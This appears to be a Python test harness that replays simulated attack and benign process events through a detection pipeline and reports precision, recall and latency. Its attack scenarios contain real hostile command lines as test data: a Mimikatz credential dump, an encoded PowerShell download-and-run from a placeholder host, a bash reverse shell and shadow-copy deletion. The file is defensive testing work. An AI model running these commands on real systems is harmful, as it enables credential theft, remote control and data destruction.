import time
from datetime import datetime
from typing import List, Dict, Any
from src.event_pipeline import process_sdk_event
from src.database import db

# Define attack test scenarios (True Positives if detected)
ATTACK_SCENARIOS = [
    {
        "name": "Mimikatz Credential Dump",
        "event": {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "user": "attacker",
            "ip": "192.168.1.50",
            "action": "process_creation",
            "status": "success",
            "resource": "mimikatz.exe",
            "command_line": "privilege::debug sekurlsa::logonpasswords exit",
            "process_name": "mimikatz.exe",
            "parent_process": "cmd.exe",
            "pid": 4812,
            "sha256": "4a8a08f09d37b7a1f2e1a3bc89f6d0f8623b3f260d8e87d890a2a4b8dfde1ab2",
            "event_type": "process_creation"
        },
        "should_detect": True
    },
    {
        "name": "PowerShell Encoded Command Bypass",
        "event": {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "user": "compromised_user",
            "ip": "10.0.0.12",
            "action": "powershell",
            "status": "success",
            "resource": "powershell.exe",
            "command_line": "powershell.exe -nop -w hidden -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vYmFkLWlwL3NoZWxsLnBzMScp",
            "process_name": "powershell.exe",
            "parent_process": "explorer.exe",
            "pid": 8092,
            "sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "event_type": "powershell"
        },
        "should_detect": True
    },
    {
        "name": "Reverse Shell Spawning",
        "event": {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "user": "www-data",
            "ip": "127.0.0.1",
            "action": "process_creation",
            "status": "success",
            "resource": "bash",
            "command_line": "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1",
            "process_name": "bash",
            "parent_process": "apache2",
            "pid": 11024,
            "sha256": "8a8f94902b37c7a1a2e1c3bc89f6d0f8623b3f260d8e87d890a2a4b8dfde1ac3",
            "event_type": "process_creation"
        },
        "should_detect": True
    },
    {
        "name": "Ransomware Shadow Copy Deletion",
        "event": {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "user": "administrator",
            "ip": "192.168.1.100",
            "action": "process_creation",
            "status": "success",
            "resource": "vssadmin.exe",
            "command_line": "vssadmin.exe delete shadows /all /quiet",
            "process_name": "vssadmin.exe",
            "parent_process": "powershell.exe",
            "pid": 1500,
            "sha256": "bcd1a0f09d37b7a1f2e1a3bc89f6d0f8623b3f260d8e87d890a2a4b8dfde1ab5",
            "event_type": "process_creation"
        },
        "should_detect": True
    }
]

# Define safe baseline scenarios (False Positives if detected as critical/incidents)
BASELINE_SCENARIOS = [
    {
        "name": "Safe Outlook Execution",
        "event": {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "user": "normal_user",
            "ip": "192.168.1.20",
            "action": "process_creation",
            "status": "success",
            "resource": "outlook.exe",
            "command_line": '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"',
            "process_name": "outlook.exe",
            "parent_process": "explorer.exe",
            "pid": 3312,
            "sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "event_type": "process_creation"
        },
        "should_detect": False
    },
    {
        "name": "Safe Systemd Service Check",
        "event": {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "user": "root",
            "ip": "127.0.0.1",
            "action": "process_creation",
            "status": "success",
            "resource": "systemctl",
            "command_line": "systemctl status sshd",
            "process_name": "systemctl",
            "parent_process": "bash",
            "pid": 5512,
            "sha256": "8a8f94902b37c7a1a2e1c3bc89f6d0f8623b3f260d8e87d890a2a4b8dfde1ac3",
            "event_type": "process_creation"
        },
        "should_detect": False
    }
]

class DetectionValidationLab:
    def __init__(self, tenant_id: int = 1):
        self.tenant_id = tenant_id

    def run_eval(self) -> Dict[str, Any]:
        """
        Replays attacks and baseline events, computes detection metrics,
        and measures detection latency.
        """
        tp = 0
        fp = 0
        tn = 0
        fn = 0
        latencies = []

        print("[+] Starting Detection Validation Lab Replay...")
        
        # 1. Replay Attacks (expect incidents created / high risk)
        for scenario in ATTACK_SCENARIOS:
            start_time = time.time()
            event_id, incident_id, _ = process_sdk_event(
                scenario["event"],
                tenant_id=self.tenant_id,
                application_id=1,
                db=db
            )
            elapsed = time.time() - start_time
            latencies.append(elapsed)
            
            # If incident created, it's a True Positive (detected)
            if incident_id:
                tp += 1
                print(f"[✓] TP: Attack '{scenario['name']}' successfully detected (Incident ID: {incident_id}). Latency: {elapsed:.3f}s")
            else:
                fn += 1
                print(f"[✗] FN: Attack '{scenario['name']}' missed.")

        # 2. Replay Baseline events (expect no incidents created)
        for scenario in BASELINE_SCENARIOS:
            start_time = time.time()
            event_id, incident_id, _ = process_sdk_event(
                scenario["event"],
                tenant_id=self.tenant_id,
                application_id=1,
                db=db
            )
            elapsed = time.time() - start_time
            latencies.append(elapsed)
            
            if incident_id:
                fp += 1
                print(f"[✗] FP: Baseline '{scenario['name']}' incorrectly flagged as incident.")
            else:
                tn += 1
                print(f"[✓] TN: Baseline '{scenario['name']}' ignored (correct). Latency: {elapsed:.3f}s")

        # 3. Calculate metrics
        precision = tp / (tp + fp) if (tp + fp) > 0 else 1.0
        recall = tp / (tp + fn) if (tp + fn) > 0 else 1.0
        f1 = 2 * (precision * recall) / (precision + recall) if (precision + recall) > 0 else 1.0
        fpr = fp / (fp + tn) if (fp + tn) > 0 else 0.0
        fnr = fn / (tp + fn) if (tp + fn) > 0 else 0.0
        avg_latency = sum(latencies) / len(latencies) if latencies else 0.0

        metrics = {
            "total_attack_replayed": len(ATTACK_SCENARIOS),
            "total_baseline_replayed": len(BASELINE_SCENARIOS),
            "true_positives": tp,
            "false_positives": fp,
            "true_negatives": tn,
            "false_negatives": fn,
            "precision": round(precision, 2),
            "recall": round(recall, 2),
            "f1_score": round(f1, 2),
            "false_positive_rate": round(fpr, 2),
            "false_negative_rate": round(fnr, 2),
            "avg_detection_latency_seconds": round(avg_latency, 4)
        }

        print("\n=== DETECTION METRICS SUMMARY ===")
        print(f"Precision: {metrics['precision']}")
        print(f"Recall: {metrics['recall']}")
        print(f"F1 Score: {metrics['f1_score']}")
        print(f"False Positive Rate: {metrics['false_positive_rate']}")
        print(f"False Negative Rate: {metrics['false_negative_rate']}")
        print(f"Avg Detection Latency: {metrics['avg_detection_latency_seconds']}s")
        print("=================================\n")

        return metrics

if __name__ == "__main__":
    lab = DetectionValidationLab(tenant_id=1)
    lab.run_eval()
